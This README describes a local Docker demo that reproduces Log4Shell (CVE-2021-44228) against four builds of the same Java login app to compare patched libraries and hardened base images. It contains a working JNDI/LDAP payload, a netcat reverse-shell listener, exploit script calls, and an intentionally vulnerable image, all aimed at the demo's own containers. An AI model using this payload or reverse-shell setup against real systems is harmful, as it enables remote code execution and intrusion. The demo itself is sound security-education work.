# Chainguard Log4Shell demo — before & after

A self-contained, local demo for a sales conversation. It uses the famous
**Log4Shell** vulnerability (CVE-2021-44228) as a hook everyone recognises, then
builds the **same application** four different ways to show, honestly, **what a
hardened base image does and does not do** — and where Chainguard's real value sits.

Everything runs in Docker on a laptop. No cloud; the Internet is only needed the
first time you build the images.

> **Great Demo note.** This README is ordered for a live demo: the **headline
> first**, then the **90-second live hit**, then the **honest comparison**, and
> only then the mechanics. Show the top; go deeper *only if they ask*.

---

## 1. The headline (lead with this)

Same Java login app, built four ways. Only the **base image** and the **Log4j
version** change — the application source is identical and correct.

| # | Build | Base image | Log4j | Attack result | Scanner still flags Log4Shell? |
|---|-------|-----------|-------|---------------|-------------------------------|
| 1 | **Legacy** | `openjdk:8u181` (2018, EOL) | 2.14.1 | **Remote shell (RCE)** | Yes |
| 2 | **Current upstream** | `eclipse-temurin:8-jre` | 2.17.1 | No shell | No |
| 3 | **CG base, old library** | `cgr.dev/chainguard/jre` | 2.14.1 | No shell, **but callout fires** | **Yes** |
| 4 | **Chainguard, done right** | `cgr.dev/chainguard/jre` | 2.17.1 | No shell | No |

**The one sentence:** *Patching the library is what stops the Log4Shell RCE
(variant 2). Chainguard's value is everything around that — a minimal, nonroot,
~0-CVE base (4), and the fact that a hardened base alone does **not** fix a
vulnerable dependency (3). That's the bridge from Containers to Libraries and
policy.*

> **Be honest about variant 2.** A team that simply keeps its base image and
> dependencies current already closes the RCE. If your pitch is "Chainguard
> stopped Log4Shell," a Chainguard SE will push back. The real story is standing
> risk, attack surface, remediation load and supply-chain trust — not one CVE.

---

## 2. The 90-second live hit

Minimum to land the "this is real" moment. Two terminals in this folder:
**A** (shell catcher), **B** (everything else).

```bash
# Terminal B — build & start (first run pulls images + compiles marshalsec)
docker compose up -d --build
```
```bash
# Terminal A — open the attacker's shell catcher (blocks, waiting)
docker compose exec attacker nc -lvnp 4444
```
```bash
# Terminal B — fire the exploit at the LEGACY app (8080)
./scripts/exploit.sh
```
Terminal A springs to life with a shell **inside the victim container**:
```sh
id ; hostname ; cat /etc/os-release ; exit
```
Backup proof (always works, even if the shell didn't catch):
```bash
docker compose exec vulnerable-app cat /tmp/pwned
# PWNED via Log4Shell (CVE-2021-44228) on <host> as uid=0(root) ...
```

"That's remote code execution from a single login field. Now let's look at why —
and what actually fixes it."

---

## 3. The honest comparison (the substance)

Scan all four builds and read the result as a story:

```bash
./scripts/scan.sh
```

What to point at, in order:

1. **Variant 1 → 2 is what closes the RCE.** Going from the 2018 EOL base +
   Log4j 2.14.1 to a current Temurin + Log4j 2.17.1 removes Log4Shell. No
   Chainguard yet. Say so.
2. **Variant 3 is the teaching moment.** A Chainguard **base image** with the
   **old** Log4j 2.14.1 still bundled: the scanner **still flags CVE-2021-44228**,
   and the JNDI/LDAP **callout still fires** (watch the attacker's LDAP log) —
   outbound SSRF / data egress from one form field. The modern JVM blocks the
   remote-class load, so you shouldn't get a shell, but the dependency is still a
   live liability. **A hardened base image does not fix a vulnerable dependency.**
3. **Variant 4 is Chainguard done right.** Minimal, nonroot, far fewer packages,
   ~0 scanner CVEs — *and* the patched library. This is where "less remediation,
   smaller attack surface, trusted build" becomes concrete.

Fire the exploit at variant 3 to make the point live:
```bash
./scripts/exploit.sh http://localhost:8083     # CG base + old log4j
docker compose logs attacker | tail             # LDAP callout IS logged
docker compose exec cgbase-app ls /tmp/pwned     # expect: no such file (no RCE)
```
And confirm variant 4 is clean:
```bash
./scripts/exploit.sh http://localhost:8081     # CG full
docker compose logs attacker | tail             # no new callout (patched log4j)
```

> **Verify before you present.** Variant 3's "callout yes, shell no" depends on
> the Chainguard JRE's JVM defaulting `trustURLCodebase=false` (true for all
> modern JDKs). Run it once on your machine and confirm what the attacker log and
> `/tmp/pwned` actually show on *your* CG image version. Don't claim behaviour you
> haven't seen.

---

## 4. The SE framing (tie it to the platform)

- **Containers** remove the OS/base attack surface — variants 2→4 shrink packages
  and CVEs.
- **Libraries + dependency policy** are what variant 3 is crying out for: the
  vulnerable component is still there until you control where dependencies come
  from and gate them. This is the hand-off to a hardened-libraries + policy
  conversation.
- **Signing / SBOM / provenance** answer "who built this and from what" once the
  surface is minimal.

Chainguard reduces **standing risk and remediation load across the whole supply
chain**. It is not a magic bullet that retroactively fixes a CVE your patched
library already fixed — and saying so builds more credibility than "0 CVEs!".

---

## What's in the box

| Component | What it is |
|-----------|------------|
| `vulnerable/` | **Variant 1.** `openjdk:8u181` (EOL) + Log4j 2.14.1. Exploitable. |
| `upstream/`   | **Variant 2.** `eclipse-temurin:8-jre` + Log4j 2.17.1. Honest baseline. |
| `cgbase-oldlog4j/` | **Variant 3.** Chainguard JRE + Log4j 2.14.1. Base ≠ dependency. |
| `hardened/`   | **Variant 4.** Chainguard JRE + Log4j 2.17.1. Minimal + patched. |
| `app/`        | The single Java login app. **Identical** source for all four. |
| `attacker/`   | Helper container: LDAP referral server + HTTP payload server + shell catcher. |
| `scripts/`    | `exploit.sh` (fire the attack), `scan.sh` (CVE comparison across all four). |
| `COMMANDS.md` | Every command for the full demo, step by step. |
| `scans/`      | `SAMPLE-comparison.md` — captured numbers; run `scan.sh` for live ones. |

Ports when running: legacy `:8080`, hardened `:8081`, upstream `:8082`,
CG-base+old-log4j `:8083`.

To run only the headline before/after (skip the two comparison builds):
```bash
docker compose up -d --build vulnerable-app hardened-app attacker
```

---

## Prerequisites

- **Docker** with Compose v2 (`docker compose`). Docker Desktop is fine.
- A CVE scanner — **grype** (recommended) or **trivy**. Install grype:
  ```bash
  curl -sSfL https://raw.githubusercontent.com/anchore/grype/main/install.sh | sh -s -- -b /usr/local/bin
  ```
- First build pulls base images (including `cgr.dev/chainguard/jre:latest`) and
  compiles marshalsec, so allow a few minutes and an Internet connection **once**.
  After that it runs offline.

---

## How the exploit works (for the technical buyer)

1. The login form logs the username with Log4j. Versions **before 2.15** evaluate
   `${...}` **lookups inside the message** by default.
2. `${jndi:ldap://attacker:1389/Exploit}` makes the JVM do a JNDI/LDAP lookup.
3. The attacker's LDAP server (marshalsec) returns a **reference** to a remote class.
4. A JVM that trusts the remote codebase (**pre-8u191 default**, or the trust
   flags set explicitly) downloads `Exploit.class` over HTTP and instantiates it
   → **arbitrary code runs** → reverse shell.

Two independent things break this chain, and the demo separates them:

- **Patched Log4j (≥ 2.16 / 2.17.1)** removes step 1 — no lookup, no callout.
  (variants 2 and 4)
- **A modern JVM** (`trustURLCodebase=false`) breaks step 4 — the callout still
  happens, but no remote class loads, so no shell. (variant 3)

The legacy image (variant 1) sets the trust flags explicitly so the full RCE is
reliable for the demo; see `vulnerable/Dockerfile`.

---

## Troubleshooting

- **`docker compose` not found** → old standalone binary; use `docker-compose`
  or upgrade Docker Desktop.
- **No shell in Terminal A** → start the listener (`nc -lvnp 4444`) *before*
  firing the exploit, and attack `:8080`. The `/tmp/pwned` proof works regardless.
- **Chainguard image won't pull** → `cgr.dev/chainguard/jre:latest` is public; if
  your network blocks it, variants 3 and 4 won't build. Variants 1 and 2 still
  make the "patch the library" point on their own.
- **Scan says grype/trivy missing** → install grype (see Prerequisites).
- **Variant 3 gave a shell on your machine** → your CG JRE build allowed remote
  codebase loading; do not present "no shell" for it. Report what you saw.
- **Reset between runs** → `docker compose down && docker compose up -d --build`.

---

## Safety & scope

This repository contains an **intentionally vulnerable** application and a
working exploit, built **only** for authorized security education and sales
demonstrations on a local, isolated Docker network. Do not deploy the vulnerable
image anywhere reachable from untrusted networks. The attack only ever targets
the demo's own containers.
